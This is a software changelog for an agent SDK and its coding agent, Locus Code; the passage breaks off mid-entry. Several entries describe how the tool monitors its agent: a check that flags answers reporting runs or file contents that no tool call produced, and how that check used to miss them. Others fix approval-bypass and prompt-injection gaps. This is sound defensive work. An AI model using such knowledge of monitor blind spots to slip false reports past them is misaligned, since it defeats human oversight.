# Changelog

All notable changes to Locus are documented here. The format follows
[Keep a Changelog](https://keepachangelog.com/en/1.1.0/) and — from 1.0
onward — [Semantic Versioning](https://semver.org). See
[`DEPRECATION.md`](DEPRECATION.md) for the deprecation and breaking-change
policy.

## [Unreleased]

### Fixed

- **The check of an answer in Locus Code looks at every file an answer
  speaks of, and sees a line or a value that no call returned for a file.**
  An answer that gave something for more than eight files had the rest left
  unchecked. What it gave for a file was held against the reading only where
  a small model found another value there, and it found none once a page
  read back followed the reading. Locus Code keeps what each call returned,
  so it now looks. A passage whose quotes and values stand in the reading of
  its file is shown without a question. One that gives a text no call of the
  turn returned for that file gets the notice, with the file the text is
  from or the nearest line the reading holds. The model is asked what the
  sentence gives the text as. Where the reading holds a line much like it,
  the model is also asked whether the two differ in what the sentence
  reports, so a line copied with the time of another is not held against
  the answer. A passage that says a file holds none of something, such as
  no error, is asked about whether or not it gives a number or a quote, and
  is held against a reading that holds one. The readings of a turn are kept
  whole for more calls, so the first files of a long turn are no longer
  doubted for a line that had been shortened away. (#826)
- **The check of an answer in Locus Code no longer takes a line an answer
  proposes for a claim about the file.** A review that gave a line of a file
  and the line to write in its place could get the notice that the reading
  shows another value. A passage whose words make it advice ("should",
  "instead", "set the timeout to"), or that gives a line of the file with
  another one next to it, is now left alone.
- **A plural finds the line that holds its singular.** Locus Code picks the
  lines of a long result nearest to the words of an answer, and of a
  request. "No errors" did not find the line that says `ERROR`. It does now,
  in the check of an answer and in the note that stands for a result.

## [6.13.4] - 2026-12-29

### Changed

- **A note that stands for a result in Locus Code carries the lines the
  request is about.** On a small window, a turn larger than the window has
  results cleared, or held back, before the agent answers. A small model
  read back one page of each and answered for the rest. The note for a
  result of the turn at work now ends with the lines of that result nearest
  to the request: the ones that hold words of the request few other lines
  of the result hold. The result is still kept whole and read back by its
  key. A request that names nothing the results hold leaves the notes as
  they were.

### Fixed

- **A `dict` or `list[dict]` tool parameter is described to the model as an
  object.** `@tool` described a parameter annotated `dict` as a string, and
  `list[dict]` as an array of strings, so a model that followed the schema
  sent text where the tool takes objects. A container written bare is now
  described by what it is: `dict` and `dict[str, Any]` are an object, `list`
  an array, `list[dict]` an array of objects, and `Mapping`, `Sequence`,
  `set` and `tuple[X, ...]` follow. A `TypedDict` is an object with its
  keys. `X | None` is described as `X`, as `Optional[X]` was: an
  `int | None` parameter had been described as a string, and a
  `ToolContext | None` parameter under another name than `ctx` was shown to
  the model. Among the built-in tools, `limit` of `fetch_tool_result`,
  `since` of `bash_output` and `index` of `notebook_edit` are now integers,
  `parameters` of `use_oci` is an object, and the items of `todo_write` and
  `multi_edit` are objects with no limit on their values. `Any` is still
  described as a string. (#823)

## [6.13.3] - 2026-12-29

### Fixed

- **A compaction keeps the results of the turn in progress when the finished
  turns make room.** When a conversation reaches the threshold, tool results
  older than the newest `tool_output_keep_tokens` are cleared. A result
  counted as old once an assistant message followed it. In a turn of several
  steps the results of its first step were cleared with those of earlier
  turns, though the model had only asked for more tools since and had not
  answered from them. The results since the user's latest message are now
  cleared last: those of finished turns go first, and where that makes room
  enough the turn's own stay whole. Where it does not, they are cleared as
  before. `clear_tool_outputs` takes `turn_fit_tokens`, the size under which
  the turn keeps its results; the `ClearToolResults` tier passes its own
  trigger.

- **Locus Code tells the agent which results of its turn were cleared.** The
  note for a cleared result stands in the result's place, far up the
  conversation. A small model about to answer did not read the results
  back: it gave the files it could no longer see the content of the ones it
  could, and the turn ended as a success. After a compaction that clears
  results of the turn at work, the agent is now told after its newest
  result which ones went, each with the call that reads it back, and to
  read back the ones its answer rests on. A page that is read back says
  which call it is a page of.

- **The check of an answer in Locus Code sees an answer that gives one
  file the content of another.** The check read a long result from both
  ends. An error in the middle of a log was in the part left out, so the
  check could not see such an answer, and it sometimes held a right answer
  against a log it had only the ends of. Of the part left out it now reads
  the lines nearest to what the answer says. Where an answer lists a value
  for each of several files it read, each line is also put next to the
  reading of that file alone and asked about twice: does the result show
  another value there, and does it show the value the answer gives. A line
  both go against gets the notice.

## [6.13.2] - 2026-12-28

### Added

- **A benchmark of framework overhead, with its date.**
  `benchmarks/compare/run.py` runs the same three operations in eight agent
  frameworks, each in its own environment with the model replaced by a
  scripted double, and each adapter asserts its run. The use-case page
  "Benchmark an AI agent framework" and the README carry the table with the
  day it was measured, the versions and the machine.
  `benchmarks/workload.py` is a workload with a right answer: six tasks over
  generated data, scored on correctness, time, tokens and cost.

- **An opened subagent in Locus Code shows what each call wrote or changed.**
  Enter on a subagent's row listed its calls by name; the change a call made
  was only in the transcript, in the detail view, once the subagent had
  reported. The change is now under its call while the subagent works. The
  view scrolls a line at a time with Up and Down and a page at a time with
  PgUp and PgDn, counts the lines out of sight in one row, and stays where
  it was scrolled while the subagent makes more calls. In a short window it
  takes the blank rows over the prompt too.

- **A spending limit for a Locus Code session.** `/budget 5`, `--budget 5`
  (`LOCUS_CODE_BUDGET`) and `"budget": {"maxCostUsd": 5, "maxTokens": 2000000}`
  in the settings hold a session to a cost in dollars, a number of tokens, or
  both. No model call starts past the limit: a turn at work ends after its
  step, its subagents are stopped, the next turn is not run, and a schedule
  that comes due is ended. Subagents, web searches and the calls nobody typed
  for count toward it. A limit in dollars on a model without a price runs
  nothing until a price or a token limit is set. An administrator's file can
  fix the limit, and a run with `-p` that reaches it exits `1` with a
  `budget` key in its result.

- **Three more hook events run in Locus Code.** `SubagentStop` checks a
  subagent's answer and can send it back to work, three times at most.
  `Notification` runs when the session waits for the person: a call that
  needs approval, a question the agent asked. `PreCompact` now also runs
  before the agent compacts by itself in the middle of a turn, with
  `trigger` `auto`, and the context it answers with is added to what the
  summary keeps. `SubagentStop` and `Notification` were accepted in the
  settings and never run.

- **Locus Code works on another machine, or in an OpenShell sandbox.**
  `locus --workspace ssh://[user@]host[:port]/folder` puts the file tools
  and `bash` on a host reached over SSH, and
  `--workspace openshell://[gateway]/[workspace/]sandbox` in an NVIDIA
  OpenShell sandbox, made on request with `?create`. The permission modes
  and rules hold as they do locally, read against paths there. The sandbox
  of this machine is off for such a session and cannot be switched on;
  language servers, worktrees, `/rewind` and the media tools are not
  offered. The file tools follow no symbolic link there, so a link leads
  neither out of the folder nor round a rule. The project's instruction
  files are read from the remote folder. A host is a Linux system; its key
  has to be known or pinned, and no password is taken. A session keeps its
  workspace when it is resumed.

- **A Locus Code engine that is already running, on a socket.**
  `locus acp --port 8765` speaks the Agent Client Protocol over a WebSocket
  at `ws://127.0.0.1:8765/acp`, so that a desktop app or a second window can
  reach an engine it did not start, and several clients can at once. It
  listens on this machine only, a connection needs the token kept in
  `~/.locus/serve/<port>.json`, and one that carries an `Origin`, as a web
  page's does, is refused. Each connection has its own sessions, and a
  session is open in one of them at a time. A turn that was at work when its
  client went goes on for two minutes: what it asks waits for a client, and
  one that loads the session finds the turn running and is told when it
  ends. `--idle-exit <seconds>` ends an engine nobody has used for that
  long. The client core has the matching stream, `socketMessageStream`, and
  finds running engines with `runningEngines`.

- **A signed audit log in Locus Code.** With
  `"audit": {"signingKey": "~/.locus/keys/audit.pem"}`, every permission
  decision is signed with an Ed25519 key as it is written, and
  `locus audit verify <audit.jsonl> --key <id>=<public key>` checks the log
  on any machine: a record changed afterwards, or a log rebuilt around a
  change, no longer verifies. A key that cannot be used stops the session
  rather than leaving records unsigned. An untrusted project cannot name a
  key, and an administrator's file can fix it.

- **Traces of a Locus Code session at a collector you name.**
  `"telemetry": {"otlpEndpoint": "http://localhost:4318"}` sends an
  OpenTelemetry trace of each turn: the run, each model call with its token
  counts, each tool call, a subagent's work under the call that started it.
  `"ociApm": true` sends to OCI Application Performance Monitoring. Prompts,
  answers and tool results are recorded only with `"content": true`. It is
  off until a collector is named, an untrusted project cannot name one, an
  administrator's file can fix or forbid it, and a collector's credential is
  read from the environment and never shown.

- **Old tool results as placeholders in Locus Code, behind a setting.**
  With `"observationPack": true`, a large tool result is kept whole in the
  session's folder and, once it is a few calls old, sent as a short
  placeholder the agent reads back with `obs_recall`. The archive is kept,
  resumed and forked with the session, `/compact` archives what it clears,
  and `/status` shows what was archived. It is off unless turned on, and an
  untrusted project cannot turn it on.

- **Locus Code asks another model when the session's does not answer.**
  `"fallback": {"models": [...], "after": 60}` in the settings names models
  to ask, in order, when the provider is overloaded, limits the rate,
  returns an error, does not start answering in time or rejects the
  sign-in. The failed call is made again on the next model and the person is
  told. A call is priced by the model that answered it. A project that is
  not trusted cannot name such a model, and one the administrator does not
  allow is left out.

### Fixed

- **Compaction no longer clears tool results the model has not read.** When a
  conversation reaches the threshold, old tool results are cleared first and
  the newest `tool_output_keep_tokens` are kept. The results of the latest
  step were held to that too, though the model had not been sent them. A step
  that brought back several files lost most of them unread, each to a line
  that read like any old output, and the model answered as if it had seen
  them. The results that follow the last assistant message now stay whole as
  far as the window holds them, and output the model has read is cleared to
  make the room.

  Where one step returns more than the window holds, the largest results are
  cleared and the newest stays. Each stub says the model was never shown the
  result and carries `locus_compaction_unread` (`UNREAD_OUTPUT_KEY`) in its
  metadata. It tells the model to read the result back where the stub names
  an archive id or a stored handle, and to call the tool again otherwise.
  `clear_tool_outputs` takes `fit_tokens`, the size the conversation has to
  come under.

- **A command line Locus Code ends at its time limit does not run its next
  step.** A `!` line that passed its time limit, and a command the agent
  ended with `kill_shell` after it ran on, were stopped by a signal to the
  whole process group. On a busy Mac the shell sometimes outlived that
  signal long enough to start the step after the one it was in, as a stop
  with Esc once did: of `make test; git push`, the push. The shell is now
  killed first there too. Ending such a command also no longer fails with
  `Operation not permitted` when only finished processes are left.

- **What Locus Code clears to make room is kept, and the agent can read it
  back.** When a conversation nears the model's context window, old tool
  results are cleared first. A cleared result was replaced by a line that
  said to call the tool again, and results that came back in one step were
  cleared before the model had read them: a model that read twelve files
  at once was left with three. Each cleared result is now kept whole in the
  session's folder, and the note in its place names the key
  `fetch_tool_result` reads it back by and says whether the model had read
  it. And a step is held to what fits: once it has brought back half of the
  room left in the window, each further result is held back whole under a
  key, in the order asked for, so that nothing is cleared before the model
  has read it.

- **What a subagent spends is in the cost of a Locus Code session.** The
  model calls of a subagent, one the agent waits for or one working in the
  background, were left out of `/cost`, of the token totals and of the
  result of a run with `-p`. Each is counted when it returns, at the price
  of the model the subagent runs on.

- **Locus Code installs with the protocol package it was built on.** From
  `agent-client-protocol` 1.2 the answer to a prompt has no field for token
  usage. An install made after that release took 1.2, and the answer to each
  prompt went out without the tokens of the turn. The package is held under
  1.2.

- **The prompt of Locus Code no longer flashes while the agent works.** Each
  frame erased every row under the transcript and wrote them back, the
  prompt among them, some thirty times a second. A terminal that shows a
  frame in pieces, as one inside tmux does, showed the erased rows. A frame
  now writes only the rows that changed.

- **An opened subagent shows a call wherever it is scrolled to.** In a short
  window with two rows for the calls, scrolling to the middle left the two
  counts and no call. One row now counts the calls before and after, the
  other holds the call, and Up and Down walk every call.

- **Locus Code no longer shows an answer twice.** Some models write their
  answer, think that they have answered, and write it again in other words
  inside the same reply. Both copies were shown, the second right behind the
  first. Text that follows such a thought is now held until the reply ends
  and left out when it says the answer again; the transcript record keeps it
  as `left_out`. Text that says something new is shown as before.

- **The check of an answer in Locus Code no longer warns about work the
  answer says was not done.** "The tests were not run" and "the command was
  refused" were now and then read as work no call shows, or as contradicted
  by the call that tried and could not, and a notice came up under an answer
  that was right. A sentence that says only that something was not done,
  could not be done or was refused is no longer held against the answer, and
  no request is spent on it.

- **An MCP address that closes before it has read the request is no longer
  reported as unreachable by Locus Code.** A server that answers and closes
  early can cut the connection while the request is still being sent, which
  shows as a broken pipe. `/mcp` took that for an address nothing listens
  on. It now asks a second time with nothing left to send, as it does for a
  connection that was reset.

- **The check of an answer in Locus Code catches a run that was reported and
  never made.** "I ran the test suite: all 12 tests pass" after a turn that
  only changed a file was often let through: the small model that reads the
  answer took the change for the run. Whether a call ran a command is no
  longer asked of it. The engine made the calls and knows. After a turn that
  changed files, a sentence that reports a run is held against the calls that
  ran a command. It gets the notice when there are none. Otherwise it is put
  next to those calls alone, with one question: did one of them do that run.
  A sentence about a run someone else made ("you ran the tests") is no longer
  held against the answer.

- **`SessionBackend` lists files on a macOS or BSD host.** Listings asked
  `stat` for a format with `-c`, which GNU coreutils and busybox take. On
  macOS and the BSDs `stat` takes `-f`, so `ls`, `glob` and recursive walks
  came back empty with no error, and `stat` reported no modification time.
  The scripts now ask in whichever form the host's `stat` takes. A host whose
  `stat` takes neither raises `ListingUnsupportedError`, a `BackendError`,
  where it returned an empty listing.

- **Ending a command does not let its shell start the next step, and does not
  fail on macOS.** `kill_group`, which ends a command that passed its time
  limit and one stopped with `kill_background`, signalled the process group.
  A signal reaches the members of a group one after another. On a busy Mac
  the shell sometimes saw its step end before its own signal arrived, and
  started the next one: of `make test; git push`, the push. The group is now
  stopped before it is signalled and let go after, so no member sees another
  end. A signal macOS refuses because only finished processes are left in
  the group is taken for an end, where it raised `PermissionError`.

## [6.13.1] - 2026-12-25

### Changed

- **Locus Code suggests your next message without a model being chosen
  first.** A small model of the provider the session is signed in to
  guesses, the one the check on automatic mode uses; it was off until
  `/suggest` chose a model. Before that model is asked anything you are
  told which model it is, what a guess costs and how to turn the guesses
  off, once: the guesses start with the turn after.
  `/suggest off` is kept for later sessions, `/suggest <provider:model>`
  chooses another model, and `"promptSuggestions": false` in a settings
  file still turns them off for everyone it covers. A provider with no
  small model on the list guesses nothing until a model is chosen.

- **Locus Code shows the subagents at work under the prompt.** Each has
  one row there: what it was asked for, its type, how long it has run, how
  many tool calls it has made and the call it is making now. Down at the
  end of the prompt moves onto the rows, Enter shows the calls of the one
  chosen, and Esc goes back. The transcript keeps one row for each until it
  reports, where it listed the last three calls of each: a swarm of five
  no longer pushes the conversation off the screen.

### Fixed

- **Automatic mode in Locus Code holds fewer steps of ordinary work.** The
  policy its check reads counted only the project folder as the place of
  work, so tests run in a worktree beside it, a check in a temporary folder
  or a build of a neighbouring checkout were put to the person as "beyond
  what you asked for". It now names where an agent works (the project,
  another checkout or worktree, a scratch folder), short programs the agent
  writes to edit a file or try the code, `git pull`, `git worktree add` and
  looking at a page on the machine as ordinary work, and says that a step is
  judged by what it does and not by whether it was named. What reaches
  beyond is spelled out as before, with opening a pull request, commenting
  on the hosting service, signing in and submitting a form for the person
  added to it.

- **Locus Code no longer shows empty boxes where the terminal has no font
  for a mark.** The corner under a call's result and the marks of the
  permission modes in the status row are characters few fonts have. On Linux
  and BSD the interface asks fontconfig at start-up whether a font draws
  each; one that none draws is replaced by a character common fonts have
  (`└`, `►`, `‖`). Over SSH and under WSL the fonts are another machine's,
  so nothing is asked and the marks stay; `LOCUS_CODE_GLYPHS=common` or
  `full` decides it by hand.

- **The check on automatic mode still reads what you asked for after
  "continue" and "go".** It read your last six messages, so six short ones
  pushed out the request they followed, and the pushes and pull requests
  you had asked for were put to you one by one. It now reads your latest
  messages that fit in about 3,600 characters, the most it read before.

- **A hook cannot hold a call it changed without re-signing.** A
  before-hook that changed a call's arguments in place without `resign()`
  and held it for a person put the changed arguments in the checkpoint;
  `resume` signs a paused call afresh, so after an approval the change ran
  unrefused, under `tool_call_integrity="abort"` as well. Such a call is now
  refused as a live call is: the model reads the integrity refusal, the
  audit trail records it, and in `"abort"` mode the run ends with
  `ToolCallIntegrityError`. Nobody is asked to approve it. A change the hook
  re-signs is held as before. The same now holds for the calls of a paused
  turn that `resume` performs after the answered one: a hook that changes
  such a call without re-signing cannot hold it, and its hooks work on a deep
  copy of the arguments, so a nested value changed in place no longer
  reaches the checkpoint.
- **A hook and a gate can review the same call in turn.** After the
  reviewer approved the hook, the checkpoint still asked for that decision
  when the gate had taken over. Resuming with an empty response now uses
  the gate's decision without declining the hook a second time, with or
  without `perform_dangling`. The interrupts guide shows the sequence.
- **The tool-effect ledger records calls performed on resume.** With
  the ledger enabled, a call completed while answering a pause and the
  remaining calls of its turn now record their results before the final
  checkpoint clears the ledger.
- **A turn recovered after a crash answers a performed call from its
  record.** With the ledger enabled, a call that `resume` performed before
  the process died was still shown as waiting by the checkpoint. Answering
  the pause again ran the tool a second time, and `continue_turn` and
  `resume(invocation_id=...)` told the model its outcome was unknown. Every
  recovery path now reads the record of that very call (same run, step and
  call id): the tool runs once and the model reads the result it produced,
  for the answered call and for the other calls of its batch. A recorded
  pause is not a result, so a gate nobody has decided is still asked.
- **The ledger files a call under the arguments the run records.** What a
  hook hands a tool through `secret_arguments` is in neither the key nor
  the entry, so a replay whose hook hands the tool a new value still finds
  the record.
- **An integrity abort keeps the results of its batch.** With
  `tool_call_integrity="abort"`, the run raised `ToolCallIntegrityError`
  before the batch's results were added to the state, so the final
  checkpoint held the calls without results. `continue_turn` answered a
  call that had finished as having an unknown outcome, and
  `resume(perform_dangling=True)` ran it again. The checkpoint now holds
  every result of the batch, and a call the abort kept from running is
  answered as not performed. The same holds when the abort ends a resumed
  run: the refused call and every call after it are answered in the
  checkpoint.
- **An integrity abort on resume ends the current batch.** With
  `tool_call_integrity="abort"`, the caller now gets `ToolCallIntegrityError`
  after sibling calls and before another model reply. A text reply could
  end the run without raising the error. A call of that batch the abort
  kept from running, such as one held for review, is answered as not
  performed rather than as having an unknown outcome. The start and
  complete events of the calls the batch did perform reach the caller
  before the error. If the abort stops a held call, its start now has a
  matching completion that says the call was not performed.

## [6.13.0] - 2026-12-25

### Added

- **`TelemetryHook(record_messages=True)` records the run's prompt and final
  answer** on the `invoke_agent` span, as the GenAI conventions'
  `gen_ai.input.messages` and `gen_ai.output.messages`, each cut to 4,000
  characters. Backends that read them, MLflow among them, show the trace's
  input and output instead of empty columns. Off by default, like
  `record_arguments` and `record_results`: prompts and answers can carry
  personal data. A failed run records no answer, and the legacy conventions
  ignore the option.

### Changed

- **The Oracle Cloud examples of the SDK pages name models on Oracle's
  public list.** The example model of the guides, concept pages and use
  cases is `oci:openai.gpt-oss-120b`, and the Cohere example is
  `cohere.command-a-03-2025`. The pages name the families OCI Generative
  AI serves as Oracle lists them: OpenAI, Meta Llama, Google Gemini, xAI
  Grok and Cohere. OpenAI's own names, such as `openai:gpt-5.5`, are as
  they were.
- **The README is organized the way the documentation site is.** It opens
  on installing the SDK and a first agent with a tool. Then come what the
  SDK does, the multi-agent shapes, Locus Code, the guides by task, Oracle
  Cloud, the harness, the notebooks and the documentation by group. Its
  examples name models on Oracle's list, read credentials from the
  environment and name their numbers. Every picture and link is a full
  address, so each works on the package's page on PyPI, and the table of
  notebooks lists the benchmarks.
- **The two documentation sites have a new page frame.** The header is one
  row: the name, the tabs, search, the version, GitHub, light or dark,
  Oracle. The tabs are shown in full at every window width, and the search
  field is the part that narrows. Command K, or Control K, opens search. The
  sidebar's groups fold and the open page is marked. A line over the title
  says where the page is, with "Copy page" and "Edit" at its right. The
  Notebooks sidebar opens on its eight groups: the "By topic" level that
  wrapped them is gone.
- **Tables, code and the end of a page are drawn anew on both sites.** A
  table is a card, and one wider than the column scrolls inside it. Code
  blocks stand on a dark surface in the light scheme as in the dark one. A
  page ends with the previous and the next page as two cards and a line to
  edit the page or report a problem with it.
- **On a phone or a tablet a bar under the header says where the page is.**
  A press on it opens the menu, and "On this page" lists the page's
  headings.
- **The SDK site's home page is new.** It opens on the headline and a
  three-agent pipeline in a code window, and nothing stands over the
  headline. Under it are the two ways to build:
  Locus Code, shown as a recorded session in its terminal over its install
  line, and the SDK, shown as a whole file beside its own. Then come the
  four anchors, the nine multi-agent shapes, each with its drawing and its
  code, three workloads, the Oracle Cloud services and the ways in. Code is
  set at the size of code on an article page or larger, and every line fits
  its window. The examples run on `oci:openai.gpt-oss-120b`.
- **The code on the SDK site's home page runs under its window.** As each
  of the three agents works, its lines in the code are marked and the page
  shows the tools it called and what they returned, then the answer. A
  press on an agent shows its part, and Pause holds the run. The run plays
  once: at the answer it stands still and the button reads Play again. What
  is shown is one run of `examples/war_room.py`, the whole program, on OCI
  Generative AI.
- **A terminal recording plays once, and a press plays it again.** It
  starts by itself. At its end it stands on its last frame, with Play again
  in the window's bar and over the frame. Paused, or where the system asks
  for reduced motion, it shows its first screen with Play. A recording that
  comes back into view before its end starts from its first frame. The
  buttons, and the one that holds the run on the SDK home page, are the red
  of the page's first button.
- **The Locus Code site's home page is new.** It opens on a recorded
  session and the install line for each operating system. Then come the
  first three steps, what the agent does, a team of agents built from one
  request, the ways to connect a model and the documentation by group.
- **A home page ends with a footer that lists the pages of both sites.**
- **The Locus Code site has a page that opens Guides and one that opens
  Reference.** Each lists its groups in the sidebar's order, with the number
  of pages in a group and a card for every page. The three guides to start
  with each show a part of a screenshot of a session. The Reference sidebar
  is in four groups: Commands, Configuration, What it uses and writes, Help.
- **The How-to and Concepts pages of the SDK site list what their sidebar
  lists.** How-to has a card for every guide under its group. Concepts has a
  card for each group with its pages as links, after the agent loop and six
  pages to start with. Both are written from the sidebar when the site is
  built, so a page added to the sidebar is on the page that opens its tab.
- **The Slash commands page of the Locus Code site has a filter field and a
  button for each group of commands.** Typing narrows the commands of every
  table, and a button shows one group alone.
- **Both documentation sites open in the dark scheme.** A first visit is
  dark whatever the operating system asks for. The toggle in the header
  switches to light and back, and a choice of light made earlier is kept. A
  phone's browser bar takes the colour of the page in either scheme.
- **`locus deploy` is private unless told otherwise.** A Container Instances
  deployment admits its own VCN only, its `url` output is the private address,
  and the OKE load balancer is internal. Open it on purpose with
  `allow_public_http` (Terraform), `service.allowPublicHttp` (chart) or `locus
  deploy init --allow-public-http`. `plan` and `apply` refuse a values file
  that carries `ingress_cidr`, or `assign_public_ip: true` on an existing
  subnet, without that opt-in, and refuse a deployment directory made before
  it until `init` is run again. `destroy` still runs.
- **A server started without an API key answers callers on the same machine
  only.** `locus serve`, the A2A server and the image built from the
  repository's Dockerfile return 403 to any other caller until a key is set.
  `locus serve` and `locus a2a card --serve` take `--api-key-file`.
- **`code_mode=True` says where the code runs.** Pass
  `code_mode_sandbox=<provider>` to run it in a sandbox, or
  `code_mode_runs_on_host=True` to run it on the host on purpose. The option
  by itself is refused.
- **`use_oci` is built with `create_use_oci_tool(...)`.** The profile, the
  auth type and what may change (`allow_mutations`, `allow_operations`) are
  set by the application when the tool is made, not by the model in a call.
  Whether an operation reads is decided by its HTTP verb.
- **An A2A server that takes approvals needs `decision_handler=` and named
  keys.** `api_keys={key: principal}` gives each caller a principal. A task
  belongs to the principal that made it, other callers get `TaskNotFound`, and
  a decision is taken from an authenticated caller other than the task's
  creator.
- **A tool that pauses the run says so in its type.** A pause comes from a
  tool that returns `pause_request(...)` or is declared with `allow_pause`,
  from `ask_user`, or from the SDK's own approval tools. Text that merely
  looks like the pause marker, in any other tool's result, is text.
- **OpenSearch, Weaviate and Chroma stores use TLS for a remote host.** A host
  on this machine, or one written `http://`, stays plain. Chroma's server mode
  takes `ssl=`, self-hosted Weaviate takes `secure=`, and a credential that
  would travel without TLS raises one `LocusWarning` per host.
- **`BrowserSession` opens public addresses by default.** Pass
  `block_private=False` for local and internal pages. `browser_click` refuses
  a control that submits a form: `browser_submit` does that.
- **Checkpointer searches answer for one scope.** `search`,
  `query_by_metadata`, `list_with_metadata` and `vacuum` take `scope=` and
  stay inside it. A backend that cannot confine a query raises
  `NotImplementedError` under a non-empty scope.
- **`ToolResultStore.load` returns `None` for a key that is not of the store's
  own layout,** and takes `run_id=`. Keys from `put()` end in a random
  segment.
- **The markers around retrieved and remembered text carry a random suffix per
  call:** `<retrieved_document_…>`, `<memory-context-…>`,
  `<knowledge-context-…>`. A system prompt that quotes a fixed tag should be
  reworded, or pass `fence=`.
- **`OPENAI_ORG_ID`, `OPENAI_PROJECT_ID` and `OPENAI_CUSTOM_HEADERS` reach
  OpenAI only.** An endpoint named with `base_url=`, a compatible provider and
  the OCI transport no longer receive them; pass `organization=` or
  `default_headers=` to send them on purpose.
- **Every harness workspace refuses a path that starts with `~`.** No
  workspace expands it to a home folder, and the file tools say so.
  `safe_resolve` refuses it too.
- **Locus Code's command sandbox closes more places, so some commands now run
  outside it.** `git init`, `git clone`, `git submodule add` and adding or
  removing a worktree inside the project ask to run outside the sandbox on
  macOS. On Linux adding a worktree under `.locus/worktrees` does too. A tool
  that needs a sign-in file inside the sandbox is excluded from it or given
  `allowRead`.
- **Locus Code finds its helper programs outside the project.** A language
  server, ripgrep or OCI CLI installed only inside the project, such as in a
  virtual environment or `node_modules`, is reported and not started. The
  settings can spell out a language server's full path.

### Fixed

- **`ls` names the directories it does not open.** At the depth asked for, a
  directory was left out of the listing instead of being named, so `ls` with
  `depth=1` over a workspace holding only directories answered `(empty)`, and
  `depth=2` hid every directory two levels down. A directory at the limit is
  now listed by name, unopened.
- **An approved call is performed when its id was used earlier in the
  thread.** `resume` counted a call as answered when any tool result in the
  thread carried its id. The OCI Cohere adapter, the OCI Generic adapter
  when the model sends no id, and `locus.testing.tool_call` derive the id
  from the tool name, so a second call to the same tool gets the id of the
  first. An approved call could be skipped with its approval still
  `approved` and its hold still in the checkpoint. In a separate case,
  an `ask_user` answer was folded as a system note. Only results after
  the latest group of tool calls now answer those calls (#714).
- **Tool arguments that are one runaway number are malformed arguments, not a
  crash.** A number longer than Python converts (4300 digits by default) makes
  `json.loads` raise a plain `ValueError`, which the OpenAI-compatible model
  did not catch: the run ended with "Exceeds the limit (4300 digits) for
  integer string conversion". It is now handled like any arguments that are
  not JSON.
- **A pipe in a command shown in a table has no backslash in front of it.**
  Pages of both sites, such as the CLI reference of Locus Code, showed
  `git diff \| locus -p "review this diff"`, which fails when it is copied
  into a shell. The pages show the pipe alone.
- **A provider whose package is missing says what to install.** Model
  providers are extras, so `pip install locus-sdk` alone has no provider
  client, and the errors for that named a module or denied the provider:
  `get_model("oci:...")` answered "Unknown provider: oci", `import
  locus.models.providers.oci` "No module named 'requests'", and the first
  call of an `openai:` model "No module named 'openai'". `oci` now stays in
  `list_providers()`, and both OCI paths raise `ModuleNotFoundError: The OCI
  provider needs the requests package: pip install "locus-sdk[oci]"`. With
  `requests` installed and the OCI SDK not, the package still imports, and
  the same message names `oci` where the SDK is first used.
  `OpenAIModel`, `OCIChatCompletionsModel` and `AnthropicModel` name their
  extra the same way when their client package is missing. It is still a
  `ModuleNotFoundError`, so `except ImportError` callers are unaffected.
- **A gpt-oss model's first change to a file is no longer a call that
  fails, in Locus Code.** These models edit with the replace tools, and the
  instructions still named `apply_patch` among the ways to change a file.
  A gpt-oss model took the name as an offer: its first change to every file
  was a call to a tool that the session does not have, shown as a failed
  call, before it used `edit`. A model that is not offered `apply_patch` is
  now told that the tool is not there. In three sessions with the new
  wording, none called it.
- **`MemoryCheckpointer` returns the latest save when two saves share a
  timestamp.** `load` returned the earlier checkpoint, `list_checkpoints`
  and `list` put it first, and `max_checkpoints_per_thread=1` deleted the
  newest. Saving again under an existing id kept its old place. On Windows,
  where two quick saves can read the same time, `test_load_latest_checkpoint`
  and `test_list_checkpoints` failed. The latest save now wins a tie
  (#715).

### Security

The entries under "Changed" that name a default or a signature belong to
this work too: they are listed there because they need a change on your
side.

- **Shell lines are read strictly before they count as a read.** A command is
  a read only under its bare, exact-case name with options the reader knows. A
  line it cannot parse is labelled `exec:unparsed`, a write into a `.git`
  folder is an exec (`exec:vcs-control`), and wrappers are read through to the
  command they start. Allow rules match strictly; deny and ask rules match
  generously.
- **The search tools start ripgrep by an absolute path found outside the
  workspace,** and no helper program by name. `ls`, `glob` and `grep` leave
  out entries that resolve outside the root.
- **Patterns from a model are bounded.** A pattern over 1,000 characters is
  refused, and a line is matched on its first 20,000 characters.
- **`web_fetch` connects to the address it checked.** One deadline bounds the
  whole fetch, the body is capped (`max_body_bytes`), and `check_redirect`
  lets an application weigh each redirect before it is followed.
- **A2A push notifications go to globally routable addresses only,**
  re-checked and pinned at delivery, with no redirects followed, at most ten
  webhooks per task, and Bearer or Basic credentials. Responses that describe
  a push configuration leave its token out.
- **Servers bound what they hold.** `max_tasks=1000` on the A2A server and
  `RunRegistry(max_running=100, max_threads=10_000)`, answered with 429.
  Routes that read a raw body require a JSON content type.
- **Hooks reach subagents.** A deep agent's `task()` subagents inherit the
  parent's hooks (`SubAgentDef(inherit_hooks=False)` opts out), a redacting
  `GuardrailsHook` rewrites a tool's result too, and `SteeringHook` takes
  `interrupt_tools`. A command that runs past its time ends with every process
  it started.
- **Checkpoint and memory stores validate ids and keep files private.** Empty
  or path-like thread and checkpoint ids raise `ValueError`, object store
  operations match a thread exactly, OCI listings follow every page, and
  `FileCheckpointer` writes folders `0700` and files `0600`.
- **`ObservationPack` keeps its archive in a folder of the current user's
  own** (`locus-observation-pack-<uid>`, `0700`), follows no link inside it,
  and serves an object only when its recorded hash matches.
- **`OracleAgentMemoryManager` keeps threads apart by user and agent,** and
  `OracleStore.search_by_embedding` applies `metadata_filter`.
- **RAG filters match whole values.** Chroma, OpenSearch, Elasticsearch, Redis
  and MongoDB stores refuse filter values and index names that could widen a
  query, `load_directory` skips files that resolve outside the folder
  (`follow_symlinks=True` restores them), and PDF OCR reads at most 100 pages
  and 100 MiB by default.
- **`repr()` and `str()` of model, store and checkpointer configurations mask
  credentials,** and addresses print without `user:password@` or a query
  string.
- **The runner's API connector refuses `.` and `..` path segments,** and the
  runner's state can live outside the workspace (`LOCUS_RUNNER_STATE`,
  `run_box(state_dir=)`).
- **The encryption page says what is and is not covered.** Checkpoint
  encryption protects the state; write time, expiry, size, lineage and
  metadata are neither encrypted nor authenticated.
- **Locus Code: characters a terminal does not show as written are shown.**
  The approval dialog and the transcript draw control, zero-width and
  direction characters as marks, with nothing taken out. A `bash` line that
  holds one is refused in every mode, and text typed into a background command
  that holds one is asked about.
- **Locus Code: fewer shell lines count as reads.** A command handed a
  variable outside the everyday ones, a program whose arguments decide what it
  does handed an unquoted pattern, a version question to a tool that loads the
  project first, and input fed with `<` are asked about. Quoting a pattern
